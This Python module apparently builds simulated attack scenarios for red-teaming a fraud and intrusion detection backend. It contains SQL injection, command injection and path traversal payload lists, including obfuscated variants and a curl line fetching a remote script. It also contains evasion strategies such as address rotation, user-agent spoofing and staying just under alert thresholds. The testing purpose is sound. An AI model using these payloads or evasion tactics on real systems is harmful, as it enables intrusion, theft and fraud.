"""P8.2: attackers who know the rules and adapt. Five attacks, each carried out in several ways.

The attacks were written after the rules, windows and limits were frozen, and nothing was tuned on their results.
They are white-box: "under the limits" uses the exact limits in backend/app/detection/rules and backend/app/risk/signals.py.
Slowing down is not a strategy of its own here, because every strategy runs at the three speeds of lab/clock.py.
"""
import copy

from lab.actors import load_scenario

BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
PLAIN = {"sqli": ["' OR 1=1--", "1 UNION SELECT name, pin FROM cards", "'; DROP TABLE users--"],
         "cmdi": ["; cat /tmp/x", "| whoami", "; curl http://198.51.100.9/x.sh"],
         "path": ["../../../../etc/passwd", "/var/log/auth.log", "..\\..\\boot.ini"]}
ENCODED = {"sqli": ["%2527%2520OR%25201%253D1--", "1 UN/**/ION SEL/**/ECT name, pin FROM cards", "&#x27;; DROP/**/TABLE users--"],
           "cmdi": [";${IFS}c''at${IFS}/tmp/x", "%257C%2520w%255Choami", "%3B%20cu%22%22rl%20http://198.51.100.9/x.sh"],
           "path": ["%252e%252e%252f%252e%252e%252fetc%252fpasswd", "%2Fvar%2F.%2Flog%2Fauth.log", "%c0%ae%c0%ae%c0%afboot.ini"]}
# These have to be evaluated, not decoded, to be understood. The normalizer does not do that, on purpose.
EVALUATED = {"sqli": ["1 || (id) LIKE (id)", "1 AND ASCII(SUBSTRING(pin,1,1))>48", "0 RLIKE 0x2e"],
             "cmdi": [";$(printf '\\167\\150\\157')", ";a=ca;b=t;$a$b x", "|/???/w?o"],
             "path": ["/???/p?sswd", "....//....//app", "file:$HOME/x"]}


def _step(name, tactic, technique, at, count, every, event, ip="attacker", user=None, jitter=0.3):
    return {"id": name, "tactic": tactic, "technique": technique, "at": at, "count": count, "every": {"value": every, "jitter": jitter},
            "source_ip": ip, "username": user, "event": event}


def _web(payloads):
    steps = [_step("scan", "reconnaissance", "T1595.002", "0s", 5, "6s",
                   {"source": "web", "event_type": "web_request", "severity": "low", "resource": "/{probe}",
                    "probes": ["login", "search", "backup", "old", "test"], "metadata": {"user_agent": "nikto/2.5"}})]
    for i, (name, tactic, technique) in enumerate((("sqli", "initial-access", "T1190"), ("path", "collection", "T1005"), ("cmdi", "execution", "T1059"))):
        steps.append(_step(name, tactic, technique, f"{2 + 2 * i}m", 3, "20s", {"source": "web", "event_type": "web_request", "severity": "info",
                     "resource": "/api/v1/search", "payloads": payloads[name], "metadata": {"user_agent": BROWSER}}))
    return {"id": "A5", "name": "Web attack", "actor": {"ip_count": 1, "ip_net": "198.51.100.0/24"}, "steps": steps}


def _base():
    """The attacks as in the development campaigns: account takeover, spraying, insider, structuring and mules, web attack."""
    found = {}
    for new, old in (("A1", "C1"), ("A2", "C3"), ("A3", "C6"), ("A4", "C7")):
        s = copy.deepcopy(load_scenario(old))
        s["id"], s["steps"] = new, [st for st in s["steps"] if "benign_kind" not in st]
        found[new] = s
    found["A5"] = _web(PLAIN)
    return found


def _by_id(scenario):
    return {s["id"]: s for s in scenario["steps"]}


def _hide_tool(attacks):
    for a in attacks.values():
        for s in a["steps"]:
            if "user_agent" in s["event"].get("metadata", {}):
                s["event"]["metadata"]["user_agent"] = BROWSER


def _rotate(attacks):
    """Nearly every request comes from another address. The insider has the 14 addresses of the office network."""
    for name, n in (("A1", 60), ("A2", 200), ("A3", 14), ("A4", 40), ("A5", 60)):
        attacks[name]["actor"].update(ip_count=n)
        for s in attacks[name]["steps"]:
            if s.get("source_ip") == "attacker":
                s["source_ip"] = "pool"


def _under_limits(attacks):
    """Every step stays just below the limit of the rule that watches it."""
    _hide_tool(attacks)
    a1 = _by_id(attacks["A1"])
    a1["recon"]["event"]["probes"] = ["help", "contact", "about", "rates"]
    a1["credential_stuffing"].update(every={"value": "45s", "jitter": 0.1})                    # 5 failures in 120 s alert
    a1["successful_login"]["at"], a1["large_transfer"]["at"] = "10m", "12m"
    a1["large_transfer"].update(count=4, every={"value": "2m", "jitter": 0.1})                 # 4 in 60 s alert
    a1["large_transfer"]["event"]["metadata"]["amount"] = {"uniform": [4000, 4900]}            # 5,000 is a weak signal
    attacks["A1"]["steps"] = [s for s in attacks["A1"]["steps"] if s["id"] != "privilege_abuse"]
    attacks["A2"]["actor"]["ip_count"] = 60                                                    # 5 users per address alert
    _by_id(attacks["A2"])["spray"]["every"] = {"value": "40s", "jitter": 0.2}
    _by_id(attacks["A2"])["spray_success"]["at"] = "60m"
    a3 = _by_id(attacks["A3"])
    a3["bulk_access"]["every"] = {"value": "150s", "jitter": 0.1}                              # 30 resources in 1 h alert
    a3["bulk_access"]["event"]["metadata"]["records"] = {"uniform": [30, 45]}                  # 2,000 records in 24 h alert
    a3["export"]["at"], a3["export"]["event"]["metadata"]["records"] = "80m", 300
    a4 = _by_id(attacks["A4"])
    a4["split_transfers"]["event"]["metadata"]["amount"] = {"uniform": [4000, 4900]}
    mule = a4["mule_fan_in"]                                                                   # 5 senders per account alert
    attacks["A4"]["steps"] = [a4["split_transfers"]]
    for n in range(3):
        part = copy.deepcopy(mule)
        part.update(id=f"mule_fan_in_{n + 1}", at=f"{10 + 30 * n}m", count=4)
        part["event"]["metadata"]["destination_account"] = f"ACC-78800{n + 1}"
        attacks["A4"]["steps"].append(part)


def _payloads(attacks, payloads):
    _hide_tool(attacks)
    for s in attacks["A5"]["steps"]:
        if s["id"] in payloads:
            s["event"]["payloads"] = payloads[s["id"]]


def _reorder(attacks):
    """The steps of the two attacks with several stages run in reverse: the money moves first, the scan comes last."""
    for name in ("A1", "A5"):
        steps = attacks[name]["steps"]
        for s, at in zip(steps, [s["at"] for s in reversed(steps)]):
            s["at"] = at


STRATEGIES = {
    "no adaptation": lambda a: None,
    "changing addresses": _rotate,
    "under the limits": _under_limits,
    "encoded payloads": lambda a: _payloads(a, ENCODED),
    "payloads that need evaluation": lambda a: _payloads(a, EVALUATED),
    "reversed order": _reorder,
    "everything at once": lambda a: (_payloads(a, EVALUATED), _under_limits(a), _rotate(a)),
}


def attacks(strategy):
    found = _base()
    STRATEGIES[strategy](found)
    return list(found.values())
